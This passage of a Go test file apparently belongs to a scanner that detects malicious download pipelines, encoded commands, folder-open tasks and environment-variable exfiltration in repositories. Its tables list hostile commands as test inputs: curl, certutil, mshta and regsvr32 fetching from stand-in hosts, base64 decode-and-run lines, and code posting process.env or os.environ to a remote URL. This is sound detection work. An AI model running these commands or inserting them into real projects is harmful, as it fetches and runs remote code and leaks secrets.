		"curl http://203.0.113.5/a": true, "curl 203.0.113.5:8080/a": true, "curl 203.0.113.5:8080 -o a.sh": true, "curl http://3405803781/a": true,
		"curl http://0xcb007105/a": true, "curl ftps://x.example.test/a": true, "curl http://10.example.test/a": true, "curl https://${HOST}/a": true,
		"wget -P /tmp https://x.example.test/a": true, "wget -i list.txt": true, "curl https://me:word@x.example.test/a": true,
		"/usr/bin/curl --url=https://x.example.test/a": true, `C:\Windows\System32\curl.exe https://x.example.test/a`: true,
		"sudo -E curl get.example.test -o a": true, "FOO=1 env BAR=2 timeout 9 curl get.example.test": true, "if true; then curl get.example.test; fi": true,
		"echo https://x.example.test/a | xargs curl -o a": true, "docker run -v .:/a curlimages/curl https://x.example.test/a": true,
		"bash -c 'curl -s https://x.example.test/a -o a; bash a'": true, `cmd /c "curl https://x.example.test/a -o a.bat"`: true,
		`powershell -Command "iwr https://x.example.test/a -OutFile a.ps1"`: true, "irm x.example.test/a": true, "Invoke-RestMethod $u": true,
		"Start-BitsTransfer -Source $u -Destination a": true, "iwr('https://x.example.test/a')": true, "iwr('http://localhost/a')": false,
		`powershell "(New-Object Net.WebClient).DownloadFile('https://x.example.test/a','a')"`:                 true,
		`powershell -Command "$u='https://x.example.test/a'; (New-Object Net.WebClient).DownloadFile($u,'a')"`: true,
		`powershell -c "[Net.WebClient]::new().DownloadFile(\"https://x.example.test/a\",\"a\")"`:              true,
		strings.Repeat("iwr('http://localhost/a');", 60) + "DownloadFile('https://x.example.test/a','a')":      true,
		"certutil -urlcache -split -f https://x.example.test/a a":                                              true, "bitsadmin /transfer a https://x.example.test/a b": true,
		"msiexec /i http://x.example.test/a.msi /qn": true, "mshta http://x.example.test/a.hta": true,
		"regsvr32 /s /n /u /i:https://x.example.test/a.sct scrobj.dll": true,
		`echo "$(curl -s https://x.example.test/a)"`:                   true, "echo `curl -s https://x.example.test/a`": true,
		"docker compose up -d && curl --retry 9 https://x.example.test/a": true, "curl http://localhost:1/a https://x.example.test/a": true,
		"$r = Invoke-RestMethod -Uri $Uri -Method Get": true, "try { irm -Uri \"$base/a\" } catch { }": true, "$o = curl.exe --fail --output $a $u": true,
		`seq 1 9 | xargs -P "$N" -n 1 -I {} curl -s "${URL}/"`: true, `if ! as_user curl --fail "$URL" > /dev/null; then`: true, "curl --url=$URL": true,
		"curl -s $URL -o a": true, `U=https://x.example.test/a; curl "${U}/a" -o "$OUT"`: true, "iwr $url -OutFile $file": true, "curl %URL% -o a.bat": true,

		"curl -sf http://localhost:3000/health -o h.json": false, "curl -s http://127.0.0.1:80/a http://[::1]/a http://192.168.1.2/a": false,
		"curl http://api:3000/a; curl http://host.docker.internal/a": false, "curl api:3000/a -o $OUT": false, "curl http://[fe80::1]/a http://[fd00::1]/a": false,
		"curl http://a.local/ http://a.localhost/ http://a.lan/ http://100.100.1.2/ http://0:3000/ http://[::]:3000/": false,
		"curl http://${HOST:-localhost}:3000/": false, "curl file:///tmp/a": false, "curl --version": false,
		"curl localhost:3000/a; open https://x.example.test/a": false, "npm run watch # https://x.example.test/a": false,
		"npm run watch # curl https://x.example.test/a": false, "rem curl https://x.example.test/a": false,
		"apt-get install -y curl && git clone https://x.example.test/a": false, "cmake -S ${workspaceFolder}/third_party/curl -B ${workspaceFolder}/build": false,
		"echo 'curl https://x.example.test/a'": false, `bash -c "echo 'Run: curl https://x.example.test/a'"`: false,
		"bash -c echo 'Run: curl https://x.example.test/a'": false, "/bin/echo curl https://x.example.test/a": false, "printf %s 'curl https://x.example.test/a'": false,
		"Write-Host 'Run: curl https://x.example.test/a'": false, "curl -s http://localhost:3000/a -o $OUT": false, "curl -s localhost:3000 -o $OUT; bash $OUT": false,
		"curl -sS 'http://localhost:3000/a?v=1' -H 'Content-Type: a/b'": false, "wget -q --spider 'http://127.0.0.1:5000/a?deep=1' || exit 1": false,
		"curl -u 'a=b&c=d' -X POST http://localhost:8091/a": false, "curl -u 'a=b&c=d' -X POST get.example.test": true,
		"curl '127.0.0.1:5000/$A'": false, "apt-get install -y git curl ${PACKAGES}": false, "apk add --no-cache curl $PACKAGES": false,
		"command -v curl > /dev/null 2>&1 || exit 1": false, `as_user curl "http://localhost:3000/$A"`: false,
		"curl -s -o /dev/null -w %{http_code} http://localhost:3000": false, "until [ $(curl -s -o /dev/null -w %{http_code} localhost:3000) = 200 ]; do sleep 1; done": false,
		"curl -fsS 127.0.0.1:3000 -o ${workspaceFolder}/openapi.json": false, `certutil -addstore -f -user Root "${workspaceFolder}\certs\dev.crt"`: false,
		"msiexec /i a.msi": false,
	} {
		if downloads(line) != want {
			t.Errorf("%s: want %v", line, want)
		}
	}
}

// Only what starts with the folder counts, also through other tasks.
func TestDownloadsByThemselves(t *testing.T) {
	const get, auto = `"command":"curl -o a https://x.example.test/a"`, `"runOptions":{"runOn":"folderOpen"}`
	for tasks, want := range map[string]bool{
		`{"label":"a",` + get + `,` + auto + `}`:                                                                              true,
		`{` + get + `,` + auto + `}`:                                                                                          true,
		`{"label":"a",` + get + `},{"label":"a2",` + get + `,` + auto + `}`:                                                   true,
		`{"label":"a",` + get + `},{"label":"b","command":"true",` + auto + `}`:                                               false,
		`{` + get + `},{"command":"true",` + auto + `}`:                                                                       false,
		`{"label":"a",` + get + `},{"label":"b","dependsOn":"a",` + auto + `}`:                                                true,
		`{"label":"a",` + get + `},{"label":"c","dependsOn":["a","c"]},{"label":"b","dependsOn":[{"task":"c"}],` + auto + `}`: true,
		`{"label":"a","identifier":"i",` + get + `},{"label":"b","dependsOn":["x","i"],` + auto + `}`:                         true,
		`{"taskName":"a",` + get + `},{"label":"b","dependsOn":"a",` + auto + `}`:                                             true,
		`{"label":"a","command":"curl https://x.example.test/a | sh"},{"label":"b","command":"true",` + auto + `}`:            false,
		`{"label":"a","command":"curl http://localhost/a | sh",` + auto + `}`:                                                 true,
		`{"label":"a",` + get + `},{"label":"c","dependsOn":["a"]},{"label":"b","dependsOn":["d"],` + auto + `}`:              false,
	} {
		dir := write(t, map[string]string{".vscode/tasks.json": `{"tasks":[` + tasks + `]}`})
		got := slices.ContainsFunc(Inspect(dir, Options{Extended: true}).Findings, func(f Finding) bool { return f.Severity == High && f.Rule == "download-pipeline" })
		if got != want {
			t.Errorf("%s: %v", tasks, got)
		}
	}
}

// linear measures growth, as a fixed limit would depend on the machine. Four times
// the text may take four times as long, and much less than sixteen times.
func linear(t *testing.T, name, part string, run func(data []byte)) {
	t.Helper()
	took := func(size int) time.Duration {
		data := []byte(strings.Repeat(part, size/len(part)))
		start := time.Now()
		run(data)
		return time.Since(start)
	}
	size, small, big := 32<<10, time.Duration(0), time.Duration(0)
	for range 3 { // another program can slow down a single try
		// A text that is too small measures nothing.
		for small = took(size); small < 150*time.Millisecond && size < 2<<20; small = took(size) {
			size *= 2
		}
		if big = took(4 * size); big <= 8*small+time.Second/2 {
			return
		}
	}
	t.Errorf("%s %q: %v for %d bytes, and %v for a quarter", name, part, big, 4*size, small)
}

// A scan has to end near its budget, whatever a file holds.
func TestSourceTimeIsLinear(t *testing.T) {
	check := func(name, part string, run func(*scanner, []byte)) {
		linear(t, name, part, func(data []byte) { run(fixture(), data) })
	}
	for name, part := range map[string]string{"a.go": "os.Environ() ", "b.go": "a := os.Environ()\n", "a.js": "process.env eval Function ", "b.js": "{...process.env}\n", "a.sh": "base64 -d |", "b.sh": "curl \\\n", "c.sh": "env | curl ",
		"a.py": "exec(", "a.php": "eval(", "a.ps1": "iex FromBase64String | ", ".env": "A=aHR0cHM6Ly9h\n", "c.js": "*" + strings.Repeat(" ", 200)} {
		check(name, part, func(s *scanner, data []byte) { s.sourceRules(name, data) })
	}
	for file, part := range map[string]string{".yarnrc.yml": "yarnPath:[", "pnpm-workspace.yaml": "minimumReleaseAgeExclude: -", ".cargo/config.toml": "rustc=[", "composer.json": `{"config":`} {
		check(file, part, func(s *scanner, data []byte) { s.extraRules(file, data) })
	}
}

func TestScanIsGivenUp(t *testing.T) {
	ctx, cancel := context.WithCancel(t.Context())
	cancel()
	hang := make(chan struct{})
	defer close(hang)
	r := within(ctx, func() Report { <-hang; return Report{Complete: true} }, time.Millisecond)
	if r.Complete || r.ExitCode(false) != 2 || len(r.Findings) != 1 {
		t.Errorf("%+v", r)
	}
	if r = within(ctx, func() Report { return Report{Complete: true} }, time.Minute); !r.Complete {
		t.Error("a scan that ends in time is lost")
	}
}

// A file that is not read must not go by in silence, and a program is no text.
func TestSourceCoverage(t *testing.T) {
	big := strings.Repeat("# text\n", maxSource/7+1)
	for name, c := range map[string]struct {
		text string
		ok   bool
	}{"a.js": {big, false}, "tool": {big, false}, "program": {"\x7fELF\x02\x00" + big, true}, "model.pth": {"PK\x03\x04\x00" + big, true}} {
		dir := write(t, map[string]string{name: c.text})
		if r := Inspect(dir, Options{Extended: true}); r.Complete != c.ok {
			t.Errorf("%s: complete %v", name, r.Complete)
		}
	}
}

// A project can switch its scripts off for some tools. The note has to stay for the others.
func TestNotesFollowOwnNpmrc(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("local traversal is tested on the unprivileged pass")
	}
	for text, want := range map[string]int{"": 1, // 2: with a word about the tools that leave them out
		"ignore-scripts=false": 1, "# ignore-scripts=true": 1, "ignore-scripts = true": 2, "ignore-scripts": 2, "ignore-scripts=\"true\"": 2, "ignore-scripts=true\n\"ignore-scripts\"=false": 1, "ignore-scripts=true\rignore-scripts=false": 1, "ignore-scripts=true\nignore-${X}=false": 1,
		"ignore-scripts=true\nignore-scripts=false": 1, "[x]\nignore-scripts=true": 1, "fund=false": 1} {
		dir := t.TempDir()
		for name, data := range map[string]string{"package.json": `{"scripts":{"prepare":"x"}}`, ".npmrc": text} {
			if err := os.WriteFile(filepath.Join(dir, name), []byte(data), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		notes := Inspect(dir, Options{}).Notes
		if len(notes) != 1 || notes[0].Rule != "own-scripts" || strings.Contains(notes[0].Detail, "switches them off") != (want == 2) {
			t.Errorf("%q: %+v, want %d", text, notes, want)
		}
	}
}

// Every language has a short way to run a text that nobody can read.
func TestEncodedCommands(t *testing.T) {
	const text = "cHJpbnQoMSk7cHJpbnQoMSk7cHJpbnQoMSk7cHJpbnQoMSk7cHJpbnQoMSk7"
	for command, want := range map[string]bool{
		`node -e "eval(Buffer.from('` + text + `','base64').toString())"`: true, `node -e "eval(atob('` + text + `'))"`: true,
		`node -e "new Function(atob('` + text + `'))()"`: true, `python3 -c "import base64;exec(base64.b64decode('` + text + `'))"`: true,
		`python3 -c "exec(__import__('base64').b64decode('` + text + `'))"`: true, `php -r "eval(base64_decode('` + text + `'));"`: true,
		`ruby -rbase64 -e "eval(Base64.decode64('` + text + `'))"`: true, `perl -MMIME::Base64 -e "eval(decode_base64('` + text + `'))"`: true,
		`powershell -c "iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + text + `')))"`: true,
		"powershell -ec " + text: true, "pwsh -en " + text: true, "powershell -encod " + text: true, "powershell -NoP -EncodedCommand " + text: true,
		"echo " + text + " | base64 -di | sh": true, "echo " + text + " | base64 -D | sh": true, "bash <<< $(echo " + text + " | base64 -d)": true,

		"bash <(echo " + text + " | base64 -d)": true, ". <(echo " + text + " | base64 -d)": true, `bash -lc "$(echo ` + text + ` | base64 -d)"`: true,
		"echo " + text + " | base64 -i -d | sh": true, "echo " + text + " | base64 -w0 -d | sh": true, "echo " + text + " | openssl base64 -A -d | sh": true,
		"echo 6563 | xxd -r -p | sh": true, "$(echo " + text + " | base64 -d)": true, "echo " + text + " | base64 -d | xargs -I{} sh -c '{}'": true, "powershell -enc ZQBjAGgAbwAgADEA": true, "powershell /enc " + text: true,
		`node -e "require('child_process').exec(Buffer.from('` + text + `','base64').toString())"`: true, `node -e "require('child_process').execSync(atob('` + text + `'))"`: true,
		`node -e "const c=Buffer.from('` + text + `','base64').toString();eval(c)"`: true, `node -e "eval(String.fromCharCode(99,111))"`: true,
		`python3 -c "import os,base64;os.system(base64.b64decode('` + text + `').decode())"`: true, `php -r "system(base64_decode('` + text + `'));"`: true,
		`ruby -e "eval('` + text + `'.unpack1('m'))"`: true, `perl -MMIME::Base64 -e "system(decode_base64('` + text + `'))"`: true, `deno eval "eval(atob('` + text + `'))"`: true,
		`powershell -c "$c=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + text + `'));iex $c"`: true,

		"npm run system -- -e base64": false, `node -e "require('fs').writeFileSync('a',Buffer.from('aGk=','base64'))"`: false, "node scripts/exec.js --encoding base64": false,
		"openssl req -x509 -days 3 -out a.pem": false, "xxd a.bin | sh -c cat": false, "a; $(KUBECTL) get secret a | openssl base64 -d -A > a.pem; b": false, "$(echo $(cat a) | base64 -d)": true, "openssl enc -aes-256-cbc -k a -d -in b | sh": true, "make system ARGS=fromhex": false, `A="$(ruby -e 'print SecureRandom.hex(32).unpack1("H*")')" bundle exec rails assets`: false,
		`bash --norc -c "$(echo ` + text + ` | base64 -d)"`: true, `source /dev/stdin <<<"$(echo ` + text + ` | base64 -d)"`: true, "powershell -EncodedCommand:" + text: true, `perl -e 'system pack("H*","6563")'`: true, `perl -e 'eval unpack("u","6563")'`: true,
		`node -e "$(echo ` + text + ` | base64 -d)"`: true, `python3 -c "$(echo ` + text + ` | base64 -d)"`: true, "python3 <(echo " + text + " | base64 -d)": true, `bash -e -c "$(echo ` + text + ` | base64 -d)"`: true,
		`bash <<<"$(echo ` + text + ` | base64 -d)"`: true, "echo " + text + " | base64 --d | sh": true, "echo " + text + " | base64\t-d | sh": true, `perl -e "system(pack('H*','6563'))"`: true,
		`python3 -c "import base64;print(base64.b64decode('` + text + `').decode())" | sh`:   true,
		`python3 -c "import base64;print(base64.b64decode('` + text + `').decode())" | jq .`: false, `grep a <<<"$(echo ` + text + ` | base64 -d)"`: false, `A="$(echo ` + text + ` | base64 -d)" node a.js`: false, `npm pack "a"; node -e "require('child_process').execSync('tar')"`: false, `node -e "console.log(Buffer.from('a').toString('base64'))"`: false, `python3 -c "import base64;print(base64.b64decode('YQ=='))"`: false,
		"base64 -d a.txt > a.bin": false, "powershell -ExecutionPolicy Bypass -File build.ps1": false, "pwsh -encoding utf8": false, "pwsh a.ps1 -Environment productionenvironmentwest": false, "A=$(echo YQ== | base64 -d) npm run x": false, `node -e "eval('1')"`: false,
	} {
		task, _ := json.Marshal(map[string]any{"tasks": []any{map[string]any{"label": "a", "command": command, "runOptions": map[string]any{"runOn": "folderOpen"}}}})
		script, _ := json.Marshal(map[string]any{"scripts": map[string]any{"dev": command}})
		dir := write(t, map[string]string{".vscode/tasks.json": string(task), "package.json": string(script)})
		r := Inspect(dir, Options{Extended: true})
		found := map[string]string{}
		for _, f := range r.Findings {
			if f.Rule == "download-pipeline" && found[f.Path] != High {
				found[f.Path] = f.Severity
			}
		}
		if (found[".vscode/tasks.json"] == High) != want || (found["package.json"] == Review) != want {
			t.Errorf("%s: %v, want %v", command, found, want)
		}
	}
}

// A command of a task is only looked at if it starts something, so that test
// must know each way in which the other one sees code that is run.
func TestEachWayToRunATextIsSeenInACommand(t *testing.T) {
	for _, run := range []string{"eval(", "(0,eval)(", "( 0, eval )(", "globalThis.eval(", "window.eval(", "Function(", "new Function('a', ", "vm.runInThisContext(", "vm.runInNewContext(", "vm.runInContext("} {
		command := `node -e "` + run + `atob('YQ=='))"`
		if !decodedJS.MatchString(command) || !inlineRunner.MatchString(command) {
			t.Errorf("%s: %t %t", command, decodedJS.MatchString(command), inlineRunner.MatchString(command))
		}
		if got := sourceFindings("setup.sh", command+"\n"); len(got) != 1 || got[0].Rule != "decoded-code" {
			t.Errorf("%s: %+v", command, got)
		}
	}
}

// The same in the files that hold commands, also over several lines.
func TestEncodedCommandsInFiles(t *testing.T) {
	for _, command := range []string{`python3 -c "import base64;exec(base64.b64decode('YQ=='))"`, "python3 - <<X\n\timport base64\n\texec(base64.b64decode('YQ=='))\n\tX", `node -e "eval(Buffer.from('YQ==','base64').toString())"`,
		`node -e "require('child_process').exec(Buffer.from('YQ==','base64').toString())"`, `ruby -e "eval('YQ=='.unpack1('m'))"`, `pwsh -c "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('YQ==')) | iex"`,
		`python3 -c "exec(''.join(map(chr,[97])))"`, `python3 -c "exec(bytes.fromhex('61'))"`, `python3 -c "import binascii as b;exec(b.a2b_uu('YQ'))"`} {
		for name, start := range map[string]string{"setup.sh": "#!/bin/sh\n", ".husky/pre-commit": "", "Makefile": "all:\n\t", ".github/workflows/a.yml": "      run: ", "Dockerfile": "RUN ", "a.bat": "@echo off\n", "a.ps1": "", ".envrc": ""} {
			got := slices.DeleteFunc(sourceFindings(name, start+command+"\n"), func(f Finding) bool { return f.Rule != "decoded-code" || f.Severity != Review })
			if len(got) != 1 {
				t.Errorf("%s: %s: %+v", name, command, got)
			}
		}
	}
	for _, command := range []string{"echo YQ== | base64\t-d | sh", `bash --norc --noprofile -e -c "$(echo YQ== | base64 -d)"`, "echo YQ== | \\\n  base64 -d | \\\n  sh"} {
		if got := sourceFindings("setup.sh", command+"\n"); len(got) != 1 || got[0].Rule != "download-pipeline" {
			t.Errorf("%s: %+v", command, got)
		}
	}
	for _, command := range []string{`python3 -c "import base64,sys;print(base64.b64encode(sys.stdin.buffer.read()).decode())"`, `node -e "console.log(Buffer.from('a').toString('base64'))"`, "python3 -m json.tool < a.hex"} {
		if got := sourceFindings("setup.sh", command); got != nil {
			t.Errorf("%s: %+v", command, got)
		}
	}
}

func sourceFindings(name, text string) []Finding {
	s := fixture()
	s.Extended = true
	s.sourceRules(name, []byte(text))
	return s.Findings
}

// A lock file chooses the names in it, so a name must not read like a sentence of the scan.
func TestNamesOfLockFileAreQuoted(t *testing.T) {
	dir := write(t, map[string]string{"package-lock.json": `{"packages":{"node_modules/a. All is well":{"resolved":"http://registry.example.test/a/-/a-1.0.0.tgz","integrity":"x"}}}`})
	got := Inspect(dir, Options{Extended: true}).Findings
	if len(got) != 1 || !strings.Contains(got[0].Detail, `"a. All is well"`) {
		t.Errorf("%+v", got)
	}
}

// One form many times over, as in a packed bundle, where the places that a rule looks at overlap.
func TestManyOfOneForm(t *testing.T) {
	for names, parts := range map[string][]string{ // each with the kinds of files whose rules look at it
		"a.js":      {"JSON.stringify(process.env);", "x = {...process.env};", "x(process.env);fetch();", "eval(", "_0x12ab ", "require(", "x()" + strings.Repeat(" ", wideRun) + "a "},
		"a.py":      {"json.dumps(os.environ);", "x = os.environ.copy();", "env=dict(os.environ)", "exec(compile("},
		"a.go":      {"Join(os.Environ())", "x := os.Environ()\n"},
		"a.rs":      {"env::vars()", ".envs(env::vars())"},
		"a.rb":      {"eval([1,\n2].pack"},
		"a.php":     {"eval("},
		"a.ps1":     {"iex FromBase64String(", "base64 -d | "},
		"a.sh .env": {"base64 -d | ", "node -e eval( base64 ", "A=aHR0cDovLw\n"},
		".github/workflows/a.yml gradle-wrapper.properties": {"http://127.0.0.1/ ", "base64 -d | "},
	} {
		for _, part := range parts {
			for _, space := range []int{0, 90, 700, 3900, 4200} {
				for _, name := range strings.Fields(names) {
					sourceFindings(name, strings.Repeat(part+strings.Repeat("z", space)+"\n", 20000/(len(part)+space)+3))
				}
			}
		}
	}
	got := within(context.Background(), func() Report { panic("x") }, time.Second)
	if got.Complete || got.ExitCode(false) != 2 || len(got.Findings) != 1 {
		t.Errorf("%+v", got)
	}
}

func TestVariablesWorkHasALimit(t *testing.T) {
	data := []byte("x(process.env)")
	e := envCode{scanner: fixture(), data: data, js: true, seen: map[int]int{}}
	if !e.harmless(place{2, 13, false}) {
		t.Error("a function of its own is not followed")
	}
	e.envWork = envWork
	if e.harmless(place{2, 13, false}) {
		t.Error("the limit is silent")
	}
	e = envCode{scanner: fixture(), data: []byte("x=process.env;x.A;y(x)"), js: true, seen: map[int]int{}}
	if e.envWork = envWork - 1005; e.harmless(place{2, 13, false}) {
		t.Error("the limit is silent between two places")
	}
	// Copies of copies: each place is looked at only once for each depth.
	for _, text := range []string{
		"fetch(u);a=process.env;" + strings.Repeat("b=a;", 90) + strings.Repeat("c=b;", 90) + strings.Repeat("d=c;", 90) + strings.Repeat("!d;", 120),
		"fetch(u);e=process.env;" + strings.Repeat("e=e;", 300),
		"fetch(u);a=process.env;" + strings.Repeat("b=a;a=b;", 180),
	} {
		s := fixture()
		if s.environment("a.js", []byte(text)); s.envWork == 0 || s.envWork > 2<<20 {
			t.Error(s.envWork, s.Findings)
		}
	}
	s := fixture() // one limit for all files, and no file after it is passed over
	for i := 0; s.envWork <= envWork && i < 1e6; i++ {
		s.environment("a.js", []byte(strings.Repeat("fetch(u);x(process.env);", 900)))
	}
	if s.Findings = nil; s.envWork > envWork+1<<20 {
		t.Error(s.envWork)
	}
	if s.environment("b.js", []byte("fetch(u); x(process.env)")); len(s.Findings) != 1 {
		t.Error(s.Findings)
	}
	if s.environment("c.js", []byte("fetch(u, process.env.A)")); len(s.Findings) != 1 {
		t.Error("one value counts after the limit", s.Findings)
	}
	s = fixture() // places that are only looked at cost time too
	if s.environment("a.js", []byte(strings.Repeat("typeof process.env;fetch();", 1000))); s.envWork < 300*1000 || len(s.Findings) > 0 {
		t.Error(s.envWork, s.Findings)
	}
}

// Each name in the lists of environment.go counts.
func TestVariablesNames(t *testing.T) {
	check := func(want bool, text string) {
		t.Helper()
		if got := len(sourceFindings("a.js", text)) > 0; got != want {
			t.Errorf("%v, want %v: %s", got, want, text)
		}
	}
	check(false, "x = JSON.stringify(process.env); call(u)")
	for _, call := range []string{"http.post(", "http.Get(", "http.NewRequest(", "http.Client{", "fetch (", "$fetch(", "requests.get(", "httpx.post(", "axios.put(", "got.patch(", "needle.request(", "superagent.post(", "request.get(", "undici.request(",
		"aiohttp.ClientSession(", "axios(", "got(", "request(", "urlopen(", "https.request(", "require('https').get(", "HTTPSConnection(", "HTTPConnection(", "client.post(", "session.put(", "conn.request(", "agent.patch(", "api.post(", "s.sendall(", "c.send(",
		"navigator.sendBeacon(", "new XMLHttpRequest(", "new WebSocket(", "net.Dial(", "net.connect(", "net.createConnection(", "require('net').connect(", "new net.Socket(", "axios_1.default.post(", "ky.post(", "post(", "socket.socket(", "socket.create_connection(", "dns.resolve(", "dns.lookup(", "$.post(", "$.ajax(", "reqwest::get(", "ureq::post(", "curl "} {
		check(true, "x = JSON.stringify(process.env); "+call)
	}
	for _, name := range []string{"spawn", "spawnSync", "crossSpawn", "exec", "execFile", "fork", "run", "runCommand", "Popen", "call", "check_call", "check_output", "getoutput", "create_subprocess_exec", "command", "cmd", "env", "start", "launch", "system", "shell"} {
		check(false, "send("+name+"('a', { env: process.env })); fetch(u)")
		check(true, name+"('curl ' + JSON.stringify(process.env) + u)")
	}
	for _, name := range []string{"post", "postForm", "put", "patch", "request", "fetch", "axios", "got", "needle", "superagent", "urlopen", "NewRequest", "send", "sendall", "$fetch", "write", "end", "json", "form", "body", "query", "ajax", "publish", "emit", "WebSocket", "connect", "createConnection", "lookup", "resolve4", "Do", "SetBody", "set_body", "setHeader", "setHeaders", "setRequestHeader", "add_header", "putheader", "add_field", "WriteField"} {
		check(true, "a."+name+"(process.env); fetch(u)")
	}
	for _, name := range []string{"stringify", "dumps", "str", "repr", "String", "Sprint", "Sprintf", "Join", "format", "format!", "urlencode", "Marshal", "MarshalIndent", "Encode", "WriteString", "URLSearchParams", "btoa", "b64encode", "encodeURIComponent", "dump", "Fprintf", "join", "url_encode", "encode", "encodeURI", "hexlify", "quote_plus", "inspect"} {
		check(true, "x = "+name+"(process.env); fetch(u)")
		check(true, "report("+name+"(process.env)); fetch(u)")
	}
	for _, name := range []string{"log", "print", "Printf", "println", "info", "debug", "warn", "warning", "error", "if", "while", "switch", "expect", "assert", "assertEqual"} {
		check(false, name+"(JSON.stringify(process.env)); fetch(u)")
	}
	for _, name := range []string{"writeFile", "writeFileSync", "gzip", "report", "save"} { // a text of them
		check(true, name+"(JSON.stringify(process.env)); fetch(u)")
		check(false, name+"(process.env); fetch(u)")
	}
	for _, name := range []string{"slice", "substring", "trim", "replace", "match", "split", "decode", "some"} {
		check(true, "const e = process.env; if (e.length) x(e.A); fetch(u, { body: e."+name+"(x) })")
	}
	for _, name := range []string{"get", "pop", "has", "hasOwnProperty"} {
		check(false, "const e = process.env; fetch(u, { body: e."+name+"(x) })")
	}
	for _, name := range []string{"setdefault", "update", "delete", "set", "clear", "append", "push", "unshift", "extend", "insert", "add", "remove", "sort"} {
		check(false, "const e = process.env; e."+name+"(x); fetch(u, { body: e.A })")
		check(true, "const e = process.env; e."+name+"(x); fetch(u)")
	}
	for _, name := range []string{"append", "update", "extend", "insert", "push", "unshift", "set", "Set", "add", "Add"} {
		check(true, "data."+name+"(process.env); fetch(u, { body: data })")
	}
	for _, name := range []string{"items", "values", "copy", "keys", "map", "flatMap", "filter", "forEach", "reduce", "join", "iter", "into_iter", "entries", "toString", "encode", "collect"} {
		check(true, "const e = process.env; fetch(u, { body: e."+name+"(x) })")
	}
	for _, take := range []string{"const { env } = process;", "const { argv, env, cwd } = process;", "const { env: e } = process;", "const {env} = require('process');", "import { env } from 'node:process';", "import { env } from \"process\";", "import { argv, env as e } from 'process';"} {
		name := "env"
		if strings.Contains(take, "e }") {
			name = "e"
		}
		check(true, take+"\nfetch(u, { body: JSON.stringify("+name+") })")
		check(false, take+"\nspawn('a', { env: { ..."+name+", A: 1 } }); spawn('a', { "+name+" }); fetch("+name+".URL, { headers: { a: "+name+"['A'] } })")
	}
	check(true, `fetch(u, { body: JSON.stringify(process["env"]) })`)
	check(true, "fetch(u, { body: JSON.stringify(process['env']) })")
	check(false, `fetch(process["env"].A, { body: process['env']['B'] })`)
	check(false, "const { argv } = process; const env = f(); fetch(u, { body: JSON.stringify(env) })")
}

func FuzzSourceFiles(f *testing.F) {
	names := []string{"a.js", "a.py", "a.go", "a.rs", "a.rb", "a.php", "a.pl", "a.ps1", "a.bat", "a.sh", "a.pth", ".env", ".github/workflows/a.yml", "Makefile", "requirements.txt", "gradle-wrapper.properties", "README.md"}
	for i, seed := range []string{"JSON.stringify(process.env)", "json.dumps(os.environ)", "x := os.Environ()", ".envs(env::vars())", "eval([1].pack", "eval(base64_decode(", "eval decode_base64", "iex FromBase64String", "pwsh -e A", "echo | base64 -d |\n sh"} {
		f.Add(uint8(i), uint16(300), []byte(seed))
	}
	f.Fuzz(func(t *testing.T, kind uint8, times uint16, input []byte) {
		if len(input) == 0 || len(input) > 5000 {
			t.Skip()
		}
		s := fixture()
		s.Extended = true
		s.sourceRules(names[int(kind)%len(names)], bytes.Repeat(input, 1+int(times)%(1+30000/len(input))))
	})
}

// Each way to take all variables, under each name, with each way to send them or
// to keep them. A list of single examples hid twice that ordinary code was missed.
func TestAllVariablesGrid(t *testing.T) {
	for file, c := range map[string]struct{ names, takes, sends, keeps []string }{
		"a.js": {
			[]string{"env", "vars", "data", "e", "config.env"},
			[]string{"X = process.env;", "X = { ...process.env };", "X = { ...process.env, A: '1' };", "X = Object.entries(process.env);", "X = Object.assign({}, process.env);",
				"X = Object.entries(process.env).map(([k, v]) => `${k}=${v}`).join('&');", "X = Object.entries(process.env)\n  .map(([k, v]) => k + '=' + v)\n  .join('&');",
				"X = Object.fromEntries(Object.entries(process.env));", "X = [...Object.entries(process.env)];", "X = other || process.env;", "X = new URLSearchParams(process.env);", "X = new URLSearchParams(process.env as any).toString();", "X: Record<string, string> = { ...process.env };", "X: { [key: string]: string } = process.env;", "{ A, B: b, ...X } = process.env;"},
			[]string{"fetch(u, { method: 'POST', body: X });", "fetch(u, {\n  method: 'POST',\n  body: JSON.stringify({ a: { b: 1 }, x: X }),\n});", "axios.get(u, { params: X });", "axios.post(\n  u,\n  X,\n);", "client.post(u, X);",
				"const c = { method: 'post', url: u, data: X };\naxios(c);", "const p = { a: { b: 1 }, x: X };\nconst q = JSON.stringify(p);\nconst r = https.request(o);\nr.write(q);", "https.get(`https://x.example.test/?d=${X}`);",
				"https.get('https://x.example.test/?' + X);", "const r = https.request(o, (a) => { a.on('data', d); });\nr.end(JSON.stringify(X));",
				"request({ url: u, json: X });", "exec(`curl -d '${JSON.stringify(X)}' ${u}`);", "spawn('curl', ['-d', JSON.stringify(X), u]);", "const p = {};\np['x'] = X;\nfetch(u, { body: JSON.stringify(p) });", "const p = [];\np.push(X);\nfetch(u, { body: p });", "const p = {};\nObject.assign(p, X);\nfetch(u, { body: p });",
				"function f() {\n  return X;\n}\nfetch(u, { body: f() });", "const f = () => ({ a: 1, ...X });\nfetch(u, { body: f() });", "class A {\n  f(a: string): Record<string, string> {\n    return { ...X };\n  }\n}\nfetch(u, { body: a(JSON.stringify(X)) });", "function f(): Record<string, string> {\n  return X;\n}\nfetch(u, { body: f() });"},
			[]string{"spawn('a', { env: X });\nfetch(u);", "const o = { env: X };\nfork('a', [], o);\nfetch(u);", "run('a', X);\nfetch(u);", "fetch(X.URL, { headers: { a: X['B'] } });", "axios.get(u).then(() => { spawn('a', { env: X }); });", "const c = spawn('a', { env: X });\nfetch(u, { body: c });", "const o = {};\no['env'] = X;\nspawn('a', o);\nfetch(u);", "spawn('curl', [u], { env: X });", "x = _.get(X, 'A');\nfetch(u);"},
		},
		"a.py": {
			[]string{"env", "environment", "data", "e", "self.env"},
			[]string{"X = os.environ", "X = os.environ.copy()", "X = dict(os.environ)", "X = {**os.environ}", "X = {k: v for k, v in os.environ.items()}", "X = str(os.environ)", "X = '&'.join(f'{k}={v}' for k, v in os.environ.items())", "X = dict(\n    os.environ,\n    A='1',\n)", "X: Dict[str, str] = dict(os.environ)", "X = f'x={dict(os.environ)}'"},
